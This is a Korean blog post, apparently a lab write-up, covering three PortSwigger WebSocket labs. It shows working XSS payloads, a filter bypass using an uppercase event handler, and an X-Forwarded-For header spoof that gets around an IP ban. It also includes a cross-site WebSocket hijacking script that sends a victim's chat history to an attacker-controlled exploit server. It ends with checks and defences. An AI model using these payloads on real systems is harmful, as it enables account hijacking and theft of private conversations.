+++
date = '2026-06-18T18:00:00+09:00'
draft = false
title = '[Lab] PortSwigger WebSocket - 핸드셰이크와 메시지의 검증 차이 분석'
summary = "PortSwigger WebSocket 3문제에서 메시지의 보낸 사람이 정해지는 시점을 확인하고, 다른 사이트에서 연 연결에 쿠키가 붙는 조건과 핸드셰이크부터 확인하는 진단 순서를 정리"
toc = true
tags = ["WebSocket", "CSWSH", "PortSwigger"]
aliases = ['/note/note-portswigger---websocket-토픽-정리-및-실습/']
+++

---

## 들어가며

쇼핑몰의 상담 채팅창에 `<p>xss</p>`를 입력하면 태그가 적용되지 않고 글자 그대로 나온다. 입력을 제대로 처리하고 있는 것처럼 보인다.

Burp의 WebSockets history에서 [이때 전송된 메시지](/write-up/portswigger/websocket/write-up-portswigger---manipulating-websocket-messages-to-exploit-vulnerabilities/)를 확인하면 다음과 같다.

```json
{"message":"&lt;p&gt;xss&lt;/p&gt;"}
```

메시지에는 내용만 있다. HTTP 요청이라면 함께 있었을 쿠키도, 보낸 사람을 나타내는 값도 없다.  
그런데 채팅 기록에는 내가 보낸 메시지가 `You`로, 상담원의 메시지는 상담원의 이름으로 표시된다.

> 서버는 이 메시지를 누가 보냈는지 어떻게 알았을까?

---

## 인코딩은 보내기 전에 끝나 있었다

메시지의 내용부터 보면 `<`가 이미 `&lt;`로 바뀌어 있다. 서버에 도착하기 전의 값이므로, 이 변환은 브라우저에서 실행된 채팅 스크립트가 한 것이다.

Burp에서 메시지를 원래의 태그로 고쳐 다시 보내면 화면에는 태그로 들어간다.

```html
<td><p>xss</p></td>
```

서버에는 변환하는 과정이 없었다. 채팅창에 입력하면 막히지만, 메시지를 직접 고쳐 보내면 그대로 전달된다.

이대로 `<script>alert(1)</script>`를 보내면 태그는 들어가지만 실행되지 않는다. 받은 메시지를 `innerHTML`로 넣기 때문이다. `innerHTML`로 넣은 `<script>`가 실행되지 않는 이유는 [이전 글](/analysis/analysis-innerhtml과-script-태그-분석/)에서 명세로 확인했다.  
`<img src=x onerror=alert(1)>`로 바꿔 보내면 상담원의 브라우저에서 `alert()`가 실행된다.

여기까지는 XSS 문제와 푸는 방법이 같다. 그런데 보낸 사람을 바꿔 보려고 하면 메시지에는 고칠 값이 없다.

---

## 쿠키는 연결할 때 한 번 실린다

채팅을 열면 메시지보다 먼저 [다음 요청](/write-up/portswigger/websocket/write-up-portswigger---cross-site-websocket-hijacking/)이 전송된다.

```http
GET /chat HTTP/2
Connection: Upgrade
Upgrade: websocket
Origin: https://<lab-id>.web-security-academy.net
Cookie: session=<session>
```

WebSocket은 HTTP 요청 하나로 시작하고, 이 요청을 핸드셰이크라고 한다. 세션 쿠키는 여기에 실린다.  
서버는 이 쿠키로 사용자를 확인한 다음 연결을 유지하고, 그 연결로 들어온 메시지는 모두 같은 사용자의 것으로 처리한다. 메시지마다 쿠키를 보내지 않아도 되는 이유가 여기에 있다.

그렇다면 이 연결을 다른 사이트에서 열면 어떻게 될까? 쿠키는 브라우저가 붙이는 것이니, 공격자의 페이지에서 연결해도 피해자의 채팅으로 이어질 수 있다.

---

## 다른 사이트에서 연 채팅

[이 문제](/write-up/portswigger/websocket/write-up-portswigger---cross-site-websocket-hijacking/)에서는 공격자의 페이지에 다음 스크립트를 넣는다.

```html
<script>
let ws = new WebSocket('wss://<lab-id>.web-security-academy.net/chat');
ws.onopen = () => ws.send("READY");
ws.onmessage = (evt) => fetch("https://<exploit-id>.exploit-server.net/" + evt.data);
</script>
```

이 채팅은 `READY`를 받으면 지난 대화를 다시 보내 준다. 피해자가 페이지를 열면 공격자 서버의 접근 로그에 대화가 한 줄씩 남는다.

```json
{"user":"You","content":"I forgot my password"}
{"user":"Hal Pline","content":"No problem carlos, it's g2161d0ktm4eivm1j6d0"}
```

피해자의 브라우저가 대신 요청하게 만든다는 점은 CSRF와 같다. 하지만 [CSRF 문제](/lab/portswigger-csrf/)에서는 대부분 요청을 보내기만 했을 뿐 응답은 읽지 못했다. 여기서는 어떻게 대화 내용까지 가져올 수 있었을까?

다른 사이트의 응답을 `fetch()`로 읽으려면 그 서버가 CORS 헤더로 허용해야 한다. WebSocket에는 이 제한이 없다. 브라우저는 핸드셰이크의 `Origin` 헤더에 어느 사이트에서 연결했는지를 적어 보내고, 받아들일지는 서버가 정한다. [RFC 6455](https://datatracker.ietf.org/doc/html/rfc6455#section-10.2)에서도 정해진 사이트에서만 쓰는 서버라면 `Origin`을 확인하라고 권한다. 이 문제의 서버는 확인하지 않았다.

그러면 남은 조건은 쿠키뿐이다. 쿠키의 `SameSite`만 바꿔 가며 WebSocket을 연결한 결과는 다음과 같다.

| `SameSite` | 다른 사이트 | 서브도메인 |
| --- | :---: | :---: |
| `None` | **O** | **O** |
| 미지정 | X | **O** |
| `Lax` | X | **O** |
| `Strict` | X | **O** |

*핸드셰이크에 쿠키가 붙으면 O. Chrome 156에서 확인한 결과*

여덟 경우 모두 연결은 되었고, 서버가 보낸 메시지도 읽을 수 있었다. 같은 페이지에서 `fetch()`로 보낸 요청은 모두 CORS 오류가 나서 응답을 읽지 못했다.

이 문제의 세션 쿠키는 `SameSite=None`이라 다른 사이트에서 연결해도 쿠키가 붙었다. `Lax`나 `Strict`였다면 연결은 되더라도 피해자의 채팅은 열리지 않는다.  
다만 서브도메인에서는 `Strict` 쿠키도 붙는다. [CSRF의 채팅 문제](/write-up/portswigger/csrf/write-up-portswigger---samesite-strict-bypass-via-sibling-domain/)에서 서브도메인의 XSS를 찾아 대화를 가져온 것이 이 경우다.

---

## 차단도 연결을 기준으로

[마지막 문제](/write-up/portswigger/websocket/write-up-portswigger---manipulating-the-websocket-handshake-to-exploit-vulnerabilities/)의 채팅에는 필터가 있다. `onerror`가 들어간 메시지를 보내면 다음 응답이 오고 연결이 끊긴다.

```json
{"error":"Attack detected: Event handler"}
```

다시 연결하려고 해도 되지 않는다. 세션 쿠키를 지워도 마찬가지이므로 IP를 기준으로 차단한 것으로 보인다.

메시지를 고쳐서는 이 차단을 풀 수 없다. IP도 쿠키처럼 연결할 때 확인하는 값이기 때문이다. Burp Repeater에서 핸드셰이크에 헤더 하나를 추가하면 다시 연결된다.

```http
X-Forwarded-For: 0.0.0.0
```

`X-Forwarded-For`는 앞단의 프록시가 원래 접속한 IP를 적어 주는 헤더다. 이 서버는 사용자가 직접 적어 보낸 값도 그대로 사용했다.

다시 연결한 뒤에는 필터만 남는다. HTML의 속성 이름은 대소문자를 구분하지 않는데 이 필터는 구분하고 있어서, 이름을 대문자로 바꾸면 통과한다.

```html
<img src=x ONERROR='alert`1`'>
```

---

## 메시지보다 먼저 볼 요청

WebSocket을 쓰는 기능을 만나면 눈에 보이는 메시지부터 고쳐 보기 쉽다. 하지만 누구의 연결인지, 어디에서 연 연결인지는 모두 핸드셰이크에서 정해진다. 그래서 핸드셰이크를 먼저 확인하고 메시지로 넘어가는 순서가 맞다고 생각한다.

| 보내 볼 것 | 확인할 것 |
| --- | --- |
| 쿠키를 지운 핸드셰이크 | 로그인하지 않아도 연결되는지 |
| `Origin`을 다른 도메인으로 바꾼 핸드셰이크 | 다른 사이트에서 연결할 수 있는지 |
| `X-Forwarded-For`를 넣은 핸드셰이크 | 사용자가 적은 IP를 사용하는지 |
| 인코딩하지 않은 메시지 | 서버나 받는 쪽에서 처리하는지 |
| 로그아웃한 뒤 같은 연결로 보낸 메시지 | 세션이 끝나도 계속 처리하는지 |

`Origin`을 바꿔도 연결된다면 세션 쿠키의 `SameSite`까지 확인해야 실제로 공격할 수 있는지 알 수 있다.  
상담 채팅에 넣은 스크립트는 상담원의 화면에서 실행된다. 실제 상담원이 연결되지 않는 환경에서 확인해야 한다.

---

## 마치며

서버는 메시지를 받기 전에 보낸 사람을 이미 알고 있었다. 연결할 때 받은 쿠키로 한 번 확인했고, 그 뒤의 메시지는 모두 그 사용자의 것으로 처리했다.  
공격자의 페이지에서 연 연결도 피해자의 쿠키가 붙으면 똑같이 처리되었다.

막아야 할 곳도 두 군데로 나뉜다. 연결할 때는 `Origin`을 허용한 목록과 비교하고, 예측할 수 없는 토큰을 함께 확인해야 한다. 메시지는 HTTP 요청의 파라미터와 똑같이 서버에서 검증하고, 받는 화면에서는 `innerHTML` 대신 `textContent`로 넣는 편이 안전하다.

---

> 참고자료  
> https://portswigger.net/web-security/websockets  
> https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking  
> https://datatracker.ietf.org/doc/html/rfc6455
